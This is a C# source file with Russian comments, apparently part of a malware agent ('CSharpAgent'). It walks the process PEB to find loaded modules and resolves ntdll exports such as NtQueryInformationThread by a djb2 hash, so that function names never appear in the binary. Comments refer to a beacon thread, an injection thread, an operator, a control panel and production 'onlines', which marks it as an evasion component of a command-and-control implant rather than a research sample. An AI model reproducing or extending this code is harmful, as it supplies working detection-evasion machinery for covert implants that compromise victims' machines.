using System;
using System.Runtime.InteropServices;
using System.Diagnostics;

namespace CSharpAgent
{
    internal class PebWalker
    {
        public static IntPtr IntPtrAdd(IntPtr p0, int p1)
        {
            return new IntPtr((IntPtr.Size == 8 ? p0.ToInt64() : p0.ToInt32()) + p1);
        }

        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate int QueryThreadInfoDelegate(
            IntPtr threadHandle,
            uint infoClass,
            ref ThreadQueryResult info,
            uint infoLength,
            out uint returnLength
        );

        // Зеркало THREAD_BASIC_INFORMATION (28 байт x86 / 48 байт x64); единственное нужное поле —
        // ThreadBlock (= TebBaseAddress). Имена NT-структуры не повторяются в коде (F-1).
        [StructLayout(LayoutKind.Sequential)]
        private struct ThreadQueryResult
        {
            public int ExitStatus;
            public IntPtr ThreadBlock;
            public IntPtr ClientIdProcess;
            public IntPtr ClientIdThread;
            public IntPtr AffinityMask;
            public int Priority;
            public int BasePriority;
        }

        // Кэши процесса. _tebCache валиден, пока агент однопоточен (beacon-поток = поток
        // десериализации = поток инжекта — контракт хоста, гл. 07 книги); при многопоточности
        // переделать на per-call запрос. Решение оператора 2026-11-16.
        private static IntPtr _tebCache;
        private static IntPtr _ntdllBase;                                     // process-wide
        private static QueryThreadInfoDelegate _queryThreadInfo;   // process-wide
        private static bool _bootFailed; // провал bootstrap единожды — навсегда (щелчок деградации)

        private static IntPtr NtdllBase()
        {
            if (_ntdllBase != IntPtr.Zero) return _ntdllBase;
            try
            {
                using (var proc = Process.GetCurrentProcess())
                    foreach (ProcessModule module in proc.Modules)
                        if (string.Equals(module.ModuleName, "ntdll.dll", StringComparison.OrdinalIgnoreCase))
                        { _ntdllBase = module.BaseAddress; break; }
            }
            catch { }
            return _ntdllBase; // без Diag: bootstrap не имеет права зависеть от Diag (reentrancy, 2026-11-16)
        }

        private static bool TryGetTebQuery(out QueryThreadInfoDelegate query)
        {
            query = _queryThreadInfo;
            if (query != null) return true;

            var ntdll = NtdllBase();
            if (ntdll == IntPtr.Zero) return false;

            // 0xE47184E7 = HashString("NtQueryInformationThread") — djb2 seed 77777, uppercase-fold.
            // Контроль алгоритма: HashString("VM") = 0x050C7374 (84702068, гл. 04 §4.6 книги).
            // Литерал имени из бинаря убран — R8.5: имя живёт только в этом комментарии.
            var ptr = ResolveExportByHash(ntdll, 0xE47184E7u);
            if (ptr == IntPtr.Zero)
                return false;

            query = (QueryThreadInfoDelegate)Marshal.GetDelegateForFunctionPointer(
                ptr, typeof(QueryThreadInfoDelegate));
            _queryThreadInfo = query;
            return true;
        }
        // D′-bootstrap (2026-11-16): TEB спрашиваем у системы через ntdll!NtQueryInformationThread
        // (класс 0 = ThreadBasicInformation, псевдо-хендл -2 = GetCurrentThread) — без DllImport,
        // без RWX-стаба. Возвращает ТОТ ЖЕ адрес, что читал ушедший стаб (доказал [boot 4] parity:
        // MATCH на x64/WOW64 + два production-онлайна в панели, 2026-11-17).
        // Провал на любом шаге = IntPtr.Zero → каскад деградации фасадов, не крах.
        public static IntPtr GetTebAddress()
        {
            if (_tebCache != IntPtr.Zero) return _tebCache;
            if (_bootFailed) return IntPtr.Zero; // защёлка: провал единожды, без ретраев и без рекурсии через Diag

            QueryThreadInfoDelegate query;
            if (!TryGetTebQuery(out query))
            {
                _bootFailed = true;
                return IntPtr.Zero;
            }

            var info = new ThreadQueryResult();
            uint returned;
            var status = query(new IntPtr(-2), 0, ref info,
                (uint)Marshal.SizeOf(typeof(ThreadQueryResult)), out returned);
            if (status != 0 || info.ThreadBlock == IntPtr.Zero)
            {
                _bootFailed = true;
                return IntPtr.Zero;
            }

            // СНАЧАЛА кэш, ПОТОМ Diag: попапы зовут User32→PEB→GetTebAddress — с тёплым кэшем
            // это мгновенный возврат; с холодным была бесконечная рекурсия (StackOverflow 2026-11-16)
            _tebCache = info.ThreadBlock;

#if DEBUG
            Diag.Show("[boot] up", "bootstrap ok · ntdll " + Diag.Hex(_ntdllBase) +
                " · TEB " + Diag.Hex(_tebCache));
#endif
            return _tebCache;
        }

        // Некролог Фазы 1 (2026-11-17): здесь жил машинный стаб — 7–11 байт (fs:[0x18] / gs:[0x30] /
        // mov x0,x18) в RWX-миге через DllImport-семя VirtualProtect. Ушёл в отставку после parity:
        // NtQueryInformationThread возвращает тот же TEB (MATCH на x64/WOW64, E2E в панели).
        public static IntPtr GetPebAddress()
        {
            IntPtr tebAddress = GetTebAddress();
            if (tebAddress == IntPtr.Zero) return IntPtr.Zero; // D′: провал запроса = честный Zero, не AV
            IntPtr pebAddress = Marshal.ReadIntPtr(IntPtrAdd(tebAddress, IntPtr.Size == 8 ? 0x60 : 0x30));
            return pebAddress;
        }

        public static IntPtr ResolveModuleFromPeb(string moduleName)
        {
            IntPtr pebAddress = GetPebAddress();
            return ResolveModuleFromPeb(pebAddress, moduleName);
        }

        public static IntPtr ResolveModuleFromPeb(IntPtr pebAddress, string moduleName)
        {
            if (pebAddress == IntPtr.Zero) return IntPtr.Zero; // D′: каскад деградации без AV
            int ldrOffset = IntPtr.Size == 8 ? 0x18 : 0x0C;
            IntPtr ldrPtr = Marshal.ReadIntPtr(IntPtrAdd(pebAddress, ldrOffset));
            if (ldrPtr == IntPtr.Zero) return IntPtr.Zero;

            int memOrderOffset = IntPtr.Size == 8 ? 0x20 : 0x14;
            IntPtr listHead = IntPtrAdd(ldrPtr, memOrderOffset);
            IntPtr listCurrent = Marshal.ReadIntPtr(listHead);

            while (listCurrent != listHead && listCurrent != IntPtr.Zero)
            {
                int inMemoryOrderLinksOffset = IntPtr.Size == 8 ? 0x10 : 0x08;
                IntPtr entryBase = IntPtrAdd(listCurrent, -inMemoryOrderLinksOffset);

                int dllBaseOffset = IntPtr.Size == 8 ? 0x30 : 0x18;
                IntPtr dllBase = Marshal.ReadIntPtr(IntPtrAdd(entryBase, dllBaseOffset));

                int bufferOffset = IntPtr.Size == 8 ? 0x60 : 0x30;
                IntPtr pwszBuffer = Marshal.ReadIntPtr(IntPtrAdd(entryBase, bufferOffset));

                if (pwszBuffer != IntPtr.Zero)
                {
                    string curModuleName = Marshal.PtrToStringUni(pwszBuffer);
                    if (!string.IsNullOrEmpty(curModuleName) && curModuleName.Equals(moduleName, StringComparison.OrdinalIgnoreCase))
                    {
                        return dllBase;
                    }
                }
                listCurrent = Marshal.ReadIntPtr(listCurrent);
            }

            return IntPtr.Zero;
        }

        public static IntPtr ResolveExportByHash(IntPtr moduleBase, ulong targetHash)
        {
            if (moduleBase == IntPtr.Zero)
                return IntPtr.Zero;

            ushort e_magic = (ushort)Marshal.ReadInt16(moduleBase);
            if (e_magic != 0x5A4D)
                return IntPtr.Zero;

            int e_lfanew = Marshal.ReadInt32(IntPtrAdd(moduleBase, 0x3C));
            IntPtr ntHeaders = IntPtrAdd(moduleBase, e_lfanew);

            uint ntSignature = (uint)Marshal.ReadInt32(ntHeaders);
            if (ntSignature != 0x00004550) // IMAGE_NT_SIGNATURE
                return IntPtr.Zero;

            IntPtr optionalHeader = IntPtrAdd(ntHeaders, 24);
            ushort optionalMagic = (ushort)Marshal.ReadInt16(optionalHeader);

            uint exportRva = 0;
            uint exportSize = 0;

            if (optionalMagic == 0x10b) // IMAGE_NT_OPTIONAL_HDR32_MAGIC
            {
                int exportDirEntryOffset = 0x60;
                exportRva = (uint)Marshal.ReadInt32(IntPtrAdd(optionalHeader, exportDirEntryOffset));
                exportSize = (uint)Marshal.ReadInt32(IntPtrAdd(optionalHeader, exportDirEntryOffset + 4));
            }
            else if (optionalMagic == 0x20b) // IMAGE_NT_OPTIONAL_HDR64_MAGIC
            {
                int exportDirEntryOffset = 0x70;
                exportRva = (uint)Marshal.ReadInt32(IntPtrAdd(optionalHeader, exportDirEntryOffset));
                exportSize = (uint)Marshal.ReadInt32(IntPtrAdd(optionalHeader, exportDirEntryOffset + 4));
            }
            else
            {
                return IntPtr.Zero;
            }

            if (exportRva == 0)
                return IntPtr.Zero;

            IntPtr exportDir = IntPtrAdd(moduleBase, (int)exportRva);

            uint numberOfFunctions = (uint)Marshal.ReadInt32(IntPtrAdd(exportDir, 0x14));
            uint numberOfNames = (uint)Marshal.ReadInt32(IntPtrAdd(exportDir, 0x18));
            uint addressOfFunctionsRva = (uint)Marshal.ReadInt32(IntPtrAdd(exportDir, 0x1C));
            uint addressOfNamesRva = (uint)Marshal.ReadInt32(IntPtrAdd(exportDir, 0x20));
            uint addressOfOrdinalsRva = (uint)Marshal.ReadInt32(IntPtrAdd(exportDir, 0x24));

            IntPtr functions = IntPtrAdd(moduleBase, (int)addressOfFunctionsRva);
            IntPtr names = IntPtrAdd(moduleBase, (int)addressOfNamesRva);
            IntPtr ordinals = IntPtrAdd(moduleBase, (int)addressOfOrdinalsRva);

            for (uint i = 0; i < numberOfNames; i++)
            {
                uint nameRva = (uint)Marshal.ReadInt32(IntPtrAdd(names, (int)(i * 4)));
                string funcName = Marshal.PtrToStringAnsi(IntPtrAdd(moduleBase, (int)nameRva));

                if (!string.IsNullOrEmpty(funcName) && HashString(funcName) == targetHash)
                {
                    ushort ordinal = (ushort)Marshal.ReadInt16(IntPtrAdd(ordinals, (int)(i * 2)));
                    if (ordinal >= numberOfFunctions)
                        return IntPtr.Zero;

                    uint functionRva = (uint)Marshal.ReadInt32(IntPtrAdd(functions, ordinal * 4));

                    if (functionRva >= exportRva && functionRva < exportRva + exportSize)
                        return IntPtr.Zero;

                    return IntPtrAdd(moduleBase, (int)functionRva);
                }
            }

            return IntPtr.Zero;
        }

        public static IntPtr ResolveFromModuleByHash(string moduleName, ulong exportHash)
        {
            IntPtr moduleBase = ResolveModuleFromPeb(moduleName);
            return ResolveExportByHash(moduleBase, exportHash);
        }

        public static uint HashString(string str)
        {
            uint hash = 77777;
            foreach (char c in str)
            {
                char uc = (c >= 'a' && c <= 'z') ? (char)(c - 32) : c;
                hash = ((hash << 5) + hash) + uc;
            }
            return hash;
        }
    }
}